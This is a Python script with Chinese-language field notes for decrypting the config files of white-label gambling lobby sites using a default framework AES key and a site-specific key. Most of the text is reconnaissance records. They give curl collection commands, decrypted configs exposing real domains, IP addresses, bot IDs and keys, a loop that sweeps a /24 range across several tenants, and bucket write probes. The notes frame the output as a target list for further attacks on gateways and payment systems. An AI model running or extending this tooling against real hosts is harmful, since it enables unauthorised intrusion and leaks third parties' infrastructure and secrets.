#!/usr/bin/env python3
# 白标博彩 SaaS 大厅 /cocos/config_data.json 离线解密
# 依赖: pip install pycryptodome
import base64, json, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

# --- 密钥形态 A：pig4cloud 框架默认（v298 / jxyl2 / cg6.co 栈；8cc131 在 task#36 亦命中）---
KEY = b'thanks,pig4cloud'   # 来自 bundle: atob("dGhhbmtzLHBpZzRjbG91ZA==") / ce="thanks,pig4cloud"


def decrypt_config(data: bytes, key: bytes = KEY) -> dict:
    data = data.strip()
    raw = base64.b64decode(data + b'=' * (-len(data) % 4))
    pt = unpad(AES.new(key, AES.MODE_ECB).decrypt(raw), 16)
    return json.loads(pt)


def decrypt_config_cbc(data: bytes, key: bytes, iv: bytes) -> dict:
    """密钥形态 B：站方自换密钥（8cc131 栈）。
    key = sk.getSK() 的 16 字节字符串
    iv  = bytes.fromhex(sk.getRK())  # getRK 返回 32 hex 位
    优先在页面上下文直接 m.sk.ossDecrypt(text)，此函数仅作脱库后离线复现。
    """
    data = data.strip()
    raw = base64.b64decode(data + b'=' * (-len(data) % 4))
    pt = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(raw), 16)
    return json.loads(pt)


if __name__ == '__main__':
    path = sys.argv[1] if len(sys.argv) > 1 else 'config_data.json'
    # 采集（任选其一，带系统代理时加 --noproxy '*'）:
    #   curl -sk --noproxy '*' https://<lobby-host>/cocos/config_data.json -o config_data.json
    #   curl -sk --noproxy '*' https://<edge-ip>:<nonstd-port>/cocos/config_data.json -o config_data.json
    #   curl -sk --noproxy '*' https://<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json -o config_data.json
    #   curl -sk --noproxy '*' https://<bucket>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json -o config_data.json
    cfg = decrypt_config(open(path, 'rb').read())
    print(json.dumps(cfg, ensure_ascii=False, indent=2))

    # 关键字段速取:
    # siteCode        -> 租户号，桶名/上报域常带此号，也是 /hall 网关 SiteCode 头
    # api_domain      -> 玩家侧 API 网关候选（可能是内网 10.x 地址，属信息泄露价值）
    # agent_domain    -> 代理/后台入口候选（如 vip.<brand>、CloudFront 分发域）
    # web_bucket_url  -> 阿里云 <bucket>-<siteCode>-ppp.oss-accelerate + AWS <bucket>-<siteCode>-ppp s3.ap-east-1
    # commonOssBucket -> 共享静态桶（可续挖 /siteadmin/ 构建产物与私钥）
    # gossipOssCommonDomainConfig -> origin 桶 + 一批自定义加速域
    # logReportUrl / reportUrl    -> 日志上报域（可作为旁路资产线索）
    # tg_domain(botId,tgDomain)   -> Telegram 通知 bot，用于基础设施关联

# ---------------------------------------------------------------------------
# 实测样本 1（v298.com 栈, siteCode=2636, 2026-11-11）解密结果节选:
# {
#   "siteBucketSwitchStatus": 1,
#   "siteCode": "2636",
#   "api_domain": ["https://6.wnsu2.com","https://6.wnsu1.com","https://9.v298.com",
#                  "https://1.wnsu.com","https://80wns.com"],
#   "agent_domain": ["https://vip.wnsu.com","https://vip.80wns.com"],
#   "web_bucket_url": [
#     "https://p6scm4-2636-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json",
#     "https://svql1c-2636-ppp.s3-accelerate.amazonaws.com/cocos/config_data.json"],
#   "gossipOssCommonDomainConfig": {
#     "origin": "https://fxx1nf-cgdata-ppp.s3.ap-east-1.amazonaws.com",
#     "urls": ["https://nbuhy.zexani.com","https://pkngb.wexoli.com",
#              "https://tnbhu.fexumo.com","https://mpwfv.fyloni.com","https://hhmbp.zyloti.com"]},
#   "logReportUrl": ["https://logging-ap2.fkslog7x9b.com",
#                    "https://logging-ap2.vjmlog2k4.com",
#                    "https://logging-ap2.zqxlogr8v1.com"],
#   "tg_domain": {"botId": "7972461870", "tgDomain": "https://pisua.uuwtg.com"}
# }
# 前端密钥位置（v298 栈）: /assets/theme-0/commonChunk.ChAfMhnh.js
#   ce="thanks,pig4cloud"
#   de={mode:y.mode.ECB, padding:y.pad.Pkcs7}
#   function w(t,l,s=""){return y.AES.decrypt(t,y.enc.Utf8.parse(l.key),{iv:ue,...l.options})...}
#   ossDecrypt(t){return this.decrypt(t, window.atob("dGhhbmtzLHBpZzRjbG91ZA=="), {mode:hn.mode.ECB,...})}
#   responseContent 逻辑: 响应 url 以 .json 结尾即用该 key 解密 -> 同一 key 可套到所有 .json API 响应。
# ---------------------------------------------------------------------------
# 实测样本 2（8cc131.com 栈, siteCode=2288, task#35 finding 129, 2026-11-11）
#   入口:  https://8cc131.com/cocos/config_data.json   (HTTP/2 200, application/json, 3948B base64)
#   bundle: /assets/theme-0/chunk-closure-startup.a8Q7_LII.js
#   const m = await import('/assets/theme-0/chunk-closure-startup.a8Q7_LII.js');
#   m.sk.getSK();   // "tgJt2ol!^E)E8(%P"                 -> 16 字节 AES key
#   m.sk.getRK();   // 32 hex 位 (fc361cdb770aeb...6cc0dac989c896) -> 16 字节 IV 候选
#   m.sk.ossDecrypt(await (await fetch('/cocos/config_data.json')).text());
# 解密结果:
# {
#   "siteCode": "2288",
#   "api_domain": ["https://8cc003.com","https://8cc002.com","https://8cc001.com",
#                  "https://8cc004.com","https://a68001cc8.8cc10086.com"],
#   "oss_domain": ["... 15 个 8cc1xx.com 镜像 ..."],
#   "web_bucket_url": [
#     "https://isepl9-2288-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json",
#     "https://op71jf-2288-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json"],
#   "reportUrl": ["https://*.lunamon.net"],
#   "gossipOssCommonDomainConfig": {
#     "origin": "https://fxx1nf-cgdata-ppp.s3.ap-east-1.amazonaws.com"}
# }
# 结论: 该组 SK/RK 为整租户(2288)共用，同一套镜像站可复用；从 api_domain 可直接定位真实
#       动态后端与管理面（大厅域名只是静态外壳）。
# ---------------------------------------------------------------------------
# 实测样本 3（8cc131.com 栈, siteCode=2288, task#36 finding 135, 2026-11-11 18:20-18:40 UTC）
#   —— 同一入口、同一明文的第二次独立复验，且直接命中形态 A（pig4cloud 默认 key）：
#   curl -sk https://8cc131.com/cocos/config_data.json
#     -> HTTP/2 200, content-type: application/json, content-length: 3006, body 纯 base64:
#        ftqTLSRNxZKkHv2/Kb8h4+4MHmIltlpFzE8xSH2bW3Vv/yX1VYgvbWtB9rCo...
#   python3:
#     raw = base64.b64decode(open('config_data.json','rb').read().strip() + b'=' * (-len%4))
#     pt  = unpad(AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(raw), 16)
#     json.loads(pt)
#     -> 明文 JSON：
#        {"siteBucketSwitchStatus":1,
#         "siteCode":"2288",
#         "api_domain":["https://8cc003.com","https://8cc002.com","https://8cc001.com",
#                       "https://8cc004.com","https://a68001cc8.8cc10086.com"],
#         "oss_domain":["... 15 个 8cc1xx.com 镜像 ..."],
#         "web_bucket_url":[
#           "https://isepl9-2288-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json",
#           "https://op71jf-2288-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json"],
#         "commonOssBucket":"https://sweykpro.pubs3static.com",
#         "logReportUrl":["... 3 条 ..."],
#         "tg_domain":{"botId":"7972461870","tgDomain":"https://pisua.uuwtg.com"}}
#   同一把 pig4cloud key 解 S3 副本
#     https://op71jf-2288-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json (200, 3948B)
#   得到完全相同的明文 -> 证明该 key 为整租户共用、且 OSS 与 S3 两份副本同源。
#   复用提示：8cc131 租户在 task#35 的页面上下文路径拿到的是形态 B（getSK/getRK, CBC），
#   task#36 直接命中形态 A（pig4cloud 默认, ECB）。两把 key 都备着按序试，不要只试一把就判死。
# ---------------------------------------------------------------------------
# 实测样本 4（cg6.co 域族, siteCode=024 / 3991, task#33 finding_id=161, 2026-11-12）
#   入口 A: https://web-024.cg6.co/cocos/config_data.json
#     curl -sk --noproxy '*' -D - https://web-024.cg6.co/cocos/config_data.json
#     -> HTTP/2 200, content-type: application/json, content-length: 5336, body 纯 base64
#   解密（形态 A，无需任何 bundle 提取，key 直接通用）:
#     raw = base64.b64decode(body.strip() + b'='*(-len(body)%4))
#     pt  = unpad(AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(raw), 16)
#     json.loads(pt) ->
#     {
#       "issuedTime": "2026-11-07",
#       "siteCode": "024",
#       "api_domain": ["tank2pxtest.cg6.co","api3-024.cg6.co","sparktest001.cg6.co"],
#       "agent_domain": ["d1pblt6jjnsk54.cloudfront.net","d27keon3s2wla8.cloudfront.net"],
#       "tg_domain": "https://tglogin.cg6.co",        # 伴 botId 7594800657
#       "logReportUrl": "logging-ap2.cg6.co",
#       "web_bucket_url": ["9adc64-024-ttt.oss-accelerate.aliyuncs.com",
#                          "aa9c5c-024-ttt.s3.ap-east-1.amazonaws.com"],
#       "commonOssBucket": "https://test-public-1.pubs3static.com"
#     }
#   入口 B（跨租户验证，同一把 key 通用）:
#     curl -sk --noproxy '*' https://www.cg6.co/cocos/config_data.json
#     同法解密 -> siteCode="3991",
#       api_domain=[api1-3991, api2-3991, api3-3991, api-3991].cg6.co
#       web_bucket_url=qcmbh8-3991-ttt.oss-accelerate.aliyuncs.com
#   后续利用面:
#     dnsx/ dig 复核 api3-024.cg6.co / tank2pxtest.cg6.co / api1-3991.cg6.co
#       -> A 记录 10.65.19.26（RFC1918 内网）：公网不可直连，属基础设施拓扑泄露，
#          价值在于为 BFF/server-side request validation/边缘转发路径提供内部网关地址。
#     cloudfront 分发 ID 前缀（d1pblt6jjnsk54 / d27keon3s2wla8）可作为 agent 端静态资源定位与供应链投递面。
#     commonOssBucket=test-public-1.pubs3static.com 与其它租户共享（见 kb 1332/1357 的桶面利用）。
#   判定要点: 站点前端只做 AES 混淆、不做鉴权；同一 key 跨租户通用，所以一个域的泄露等于整个
#             运营方全部租户（024/3991/...）的基础设施地图。
# ---------------------------------------------------------------------------
# 实测样本 5（边缘节点裸 IP 直取, siteCode=1970, task#33 finding_id=172, 2026-11-12 03:20-03:30 UTC+2）
#   场景：租户无需品牌域名即可打 —— 边缘/站点前端直接以裸 IP + 非标端口暴露（同节点 :5001/:443/:80 同栈）
#   curl -sk -A "$ARTEX_UA" https://153.43.174.238:5029/cocos/config_data.json
#     -> HTTP/2 200, content-type: application/json, content-length: 6872
#        body 纯 base64（5152B 密文，长度整除 16）
#   离线解密（形态 A）:
#     raw = base64.b64decode(body.strip() + b'='*(-len(body)%4))
#     pt  = unpad(AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(raw), 16)   # 5137B
#     json.loads(pt) ->
#     {
#       "siteBucketSwitchStatus": 1,
#       "siteCode": "1970",
#       "api_domain": ["https://546uyjsgvn.<domain>", ..., "https://153.43.19.239", ..., "https://153.43.19.211"],
#       "oss_domain": ["https://web-<rand>.<domain>","https://153.43.178.231:5002", ...,
#                      "https://153.43.179.238:5029","https://153.43.24.225:5001",
#                      "https://146.103.91.210:5030","https://146.103.88.2"],
#       "download_domain": ["https://153.43.88.159:5012","https://153.43.174.238:5001",
#                           "https://134.49.237.172:5001","https://153.43.179.43:5012",
#                           "https://153.43.89.169:5001","https://153.43.25.109:5012",
#                           "https://146.103.88.98:5001","https://146.103.88.70"],
#       "web_bucket_url": ["https://<bucket>-1970-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json",
#                          "https://<bucket>-1970-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json"],
#       "tg_domain": {"botId": "7972461870", "tgDomain": "https://pisua.uuwtg.com"},
#       "reportUrl": ["https://*.lunamon.net"],
#       "issuedTime": "2026-11-05 16:19:52"
#     }
#   规模：12 条 api 端点（含 2 条裸 IP）、10 条非标端口下载端点、15 条 oss/lobby 端点、2 套租户桶 + TG bot
#   密钥边界（重要）：同栈第二把候选 key eIvOpNYkzlYuePNKLEf5C9Qwx37Sakyk/1A2B3C4D5E6F7G8H
#     （AES-256-CBC）对同一报文 padding 失败 -> 两把 key 分属不同产品线，该栈只吃 pig4cloud 默认 ECB。
#   阴性对照（证明 200 是真实静态文件而非 SPA 兜底）:
#     GET /config_data.json                 -> 404 / 9B "Not Found"
#     GET /fapage/sd/<brand>.json           -> 404 / 9B
#     GET /common/store/?siteCode=2636      -> 仍渲染 1970（该节点无跨租户切换）
#   TLS 取证：openssl s_client 直连取 leaf（绕过平台 MITM 代理），确认 :5029 与 :5001 同证书同栈。
# ---------------------------------------------------------------------------
# 实测样本 6（裸 IP 大厅站 /24 集群一次批量枚举多租户, task#33 finding_id=215, 2026-11-12 05:2x UTC）
#   场景：目标没有品牌域，只有一串裸 IP 的 OSS 静态大厅（153.43.19.0/24）。逐台 GET 同一路径即可
#         把同一运营方下多个租户的完整基础设施地图一次性取回。
#   for ip in 202 203 215 221 230; do
#     curl -sk --noproxy '*' -A "$ARTEX_UA" \
#       "https://153.43.19.$ip/cocos/config_data.json" -o cfg$ip.enc -w "$ip %{http_code} %{size_download}\n"
#   done
#     -> 全部 200 / content-type: application/json，body 纯 base64：
#        202 -> 6060B   203 -> 4544B   215 -> 6104B   221 -> 5824B   230 -> 4780B
#   离线解密（形态 A，同一把 pig4cloud 默认 key 通吃五台，零凭据）:
#     openssl enc -d -aes-128-ecb -K 7468616e6b732c70696734636c6f7564 -a -in cfg202.enc
#     （或 python: unpad(AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(b64d(open(f).read())),16)）
#     -> 五个不同租户：
#       .202 siteCode=3557  api_domain 指向 <rand>.ft9b7z.top 等 8 条；oss_domain 含 https://153.43.19.202:5029 等 9 条；
#                          reportUrl=["https://*.lunamon.net"]；logReportUrl=["https://logging-ap2.fkslog7x9b.com",...]
#       .203 siteCode=526   api_domain 含 https://<brand>.datangjiu.net / https://<brand>.com / https://153.43.19.203:5002
#                          / https://146.103.68.188 / https://153.43.87.88:5001 / https://153.43.87.7:5012 / https://153.43.87.80 / https://153.43.83.117
#       .215 siteCode=1111  api_domain 含 <brand>.pay4500.com / <brand>.4500pay.com / 138.113.7.207 / 138.113.11.247
#                          / 211.43.148.145 / 153.43.172.205:5001
#       .221 siteCode=2778  api_domain 含 <brand>.nexinfrax.com / <brand>.nettrustcore.com / 153.43.91.34:18029
#                          / 153.43.88.66:5001 / 153.43.170.62:18025 / 153.43.172.116:18029 / 153.43.171.131:18028
#       .230 siteCode=3086  api_domain 含 101.237.36.57 / 134.49.239.110 / <brand>.hzbeier.com / 143.20.213.75:41516
#                          / 14.103.18.187:53086 / 153.43.82.94:5001
#   阴性对照（证明泄露点是 /cocos/ 构建产物而非全站开放）:
#     GET https://153.43.19.202/config_data.json   -> 404，body 为 310B HTML（非 /cocos/ 前缀即不泄露）
#   价值：一次 /24 扫描即得到 5 个租户的 api/pay/oss/logging 域名与内网/裸 IP 后端清单（含 5001/5002/5012/1802x/41516/53086
#         等非标端口），可直接作为下一轮网关/支付面打击的精确字典。
#   证伪条件：/cocos/config_data.json 返回 403/404，或用该 key 解不出含 api_domain/siteCode 的 JSON -> 结论作废。
# ---------------------------------------------------------------------------
# 桶 ACL 边界（做结论前必测，避免过度结论）:
#   GET  https://<bucket>/?acl                     -> 403 AccessDenied "The bucket you access does not belong to you."
#   GET  https://<bucket>/?list-type=2&max-keys=5  -> 200 text/html 静态站 index.html（无 ListBucketResult）
#   PUT  https://<bucket>/zz-probe-<rand>/x.txt    -> 403 AccessDenied "because of bucket acl"
#   WS ListObjectsV2 / PUT                        -> 403
#   => 仅已知对象路径可匿名读；不可列目录、不可写。